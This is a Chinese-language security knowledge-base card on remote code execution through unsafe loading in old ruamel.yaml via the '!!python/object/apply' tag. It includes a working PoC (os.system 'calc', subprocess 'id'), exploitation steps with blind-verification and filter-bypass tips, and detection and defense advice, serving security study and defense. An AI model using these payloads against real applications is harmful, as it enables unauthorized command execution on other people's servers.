---
id: web-python-deserialization-ruamel-yaml-load-unsafe-object-apply-rce
title: ruamel.yaml load 默认不安全加载器：!!python/object/apply:os.system 反序列化直接执行命令
type: scenario
domain: web
path: web/python/deserialization
technique: ruamel-yaml-load-unsafe-object-apply-rce
aliases:
- ruamel.yaml 反序列化
- ruamel.yaml load RCE
- ruamel yaml object/apply
- YAML 反序列化 ruamel
tags:
- python
- ruamel.yaml
- yaml
- deserialization
- rce
- object-apply
severity: critical
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V727
  verified_at: '2026-11-14T04:57:32+08:00'
  notes: 已对照原文 content.md 全文与 10 张图逐张核对：img/10 为 import ruamel.yaml + poc=b'!!python/object/apply:os.system\n- calc' + ruamel.yaml.load(poc)，右侧计算器已弹出，原文并注明'虽然回显报错但仍可执行'，与卡内 PoC 及'报错不代表未执行'一致；原理（继承 PyYAML Constructor 体系、find_python_name+make_python_instance、旧 API load 默认不安全）与 img/01-05、08-09 的 Constructor.py 源码一致。dedup 报告（11927-...-dedup.json）推荐 new，top 候选均为 PyYAML 同族卡（默认 Loader、FullConstructor 绕过、python/name），机制同源但库不同（ruamel.yaml 库内无其他卡），不构成重复；dup-scan.json 无涉及本卡的 pair。原文未标注 ruamel 版本，'旧版'边界如实保留，未设置 versions；PoC 未本机复跑；frontmatter 无 sources/source_url（原文 URL 见 meta.json）。原文 5 项 skipped 判断复核成立：PyYAML<=5.1 默认 Loader、>5.1 FullLoader 绕过、python/name 认证绕过分别对应既有已验证卡；python/module+上传仅为思路无截图；YAML 语法为背景知识。
---

## 一句话结论

除 PyYAML 外，旧版 `ruamel.yaml` 的 `ruamel.yaml.load()` 同样默认使用不安全加载器，解析用户可控 YAML 时会处理 `!!python/object/apply:` 标签并调用任意 Python 可调用对象；提交 `!!python/object/apply:os.system ["calc"]` 即可在解析阶段执行系统命令（即使界面报 traceback，命令已执行）。

## 原理

- ruamel.yaml 是 PyYAML 的一个分支/兼容实现，沿用 YAML 的 `!!python/object/apply`、`!!python/object/new` 等 Python 标签与 Constructor/UnsafeConstructor 体系；旧版的 `ruamel.yaml.load(data)` 不强制指定安全 Loader，等价于 PyYAML 5.1 之前的默认不安全行为。
- 解析到 `!!python/object/apply:<module>.<func>` 时，加载器通过 `find_python_name` 导入模块并 `getattr` 取到函数，再把 YAML 序列参数作为 `*args` 调用——`os.system`、`os.popen`、`subprocess.*` 都是可用目标。
- 与 PyYAML 的差别仅在库实现与默认 Loader 策略：若使用 `ruamel.yaml.YAML(typ='safe')` 或新版默认安全模式，则不执行 Python 标签；旧 API `load()` 属于危险用法。
- 文章实测中命令执行成功（弹出计算器），但解析过程因对象类型/参数返回异常而打印 traceback——报错不代表未执行，利用判定应看副作用而非返回值。

## 触发条件

- 应用使用旧版 `ruamel.yaml` 且调用 `ruamel.yaml.load()`（或等价的未指定安全 Loader 的 API）解析用户可控 YAML。
- 目标进程可访问 `os`、`subprocess` 等模块（默认 builtins/标准库即可）。
- 输入的 YAML 未被前置关键字过滤（过滤 `!!python` 时可参考 PyYAML 的 `%TAG`、编码等绕过）。

## 利用步骤

1. 确认解析面：提交合法 YAML 能正常解析，提交 `!!python/object/apply:os.system ["echo pwn"]` 后出现命令副作用（文件、回连、延时）即存在不安全加载。
2. 无回显时用带外/延时验证：`os.system ["sleep 5"]`、`os.popen` 写文件或 DNS 外带。
3. 需要回显时改用能返回值的函数（如 `subprocess.check_output`）或把命令输出写入可访问文件。
4. 若 `!!python` 被过滤，尝试 `%TAG` 重定义前缀、`!!python/object/new`、仅 `!!python/name` 引用等变体（与 PyYAML 相同的对抗面）。

## PoC

```python
import ruamel.yaml

poc = b"""!!python/object/apply:os.system
- calc"""
ruamel.yaml.load(poc)   # 旧版默认不安全 Loader：calc 被启动（可能同时打印 traceback）
```

```text
Linux 回显变体：
!!python/object/apply:subprocess.check_output [["id"]]
```

## 变体与关联

- 变体：`!!python/object/new`、`!!python/object`、`!!python/module`、`!!python/name` 等标签在旧版 ruamel 中同样可用。
- 关联：[[web-python-deserialization-pyyaml-default-loader-object-apply-rce]]（PyYAML 旧版默认 Loader 的同源问题，机制一致、库不同）、[[web-python-deserialization-pyyaml-fullconstructor-bypass-object-new]]（PyYAML 新版限制绕过）、[[web-python-deserialization-pyyaml-python-name-identity-bypass]]（name 标签认证绕过）。
- 边界：ruamel.yaml 新版默认安全模式、显式 `YAML(typ='safe')`、仅 `safe_load` 的代码不受影响；原文未标注具体版本，测试环境为 2023 年旧 API。

## 检测与防御

- 检测：请求体/上传配置中出现 `!!python/object/apply`、`object/new`、`python/name`、`python/module`；Python 进程异常 spawn 子进程；YAML 解析报 `ConstructorError` 但伴随命令副作用。
- 防御：使用 `ruamel.yaml.YAML(typ='safe')` 或 `safe_load`，禁止解析 Python 标签；升级 ruamel.yaml 并统一封装安全加载函数；对用户可控 YAML 做结构白名单校验；WAF 拦截 `!!python` 与 `%TAG` 前缀重定义。
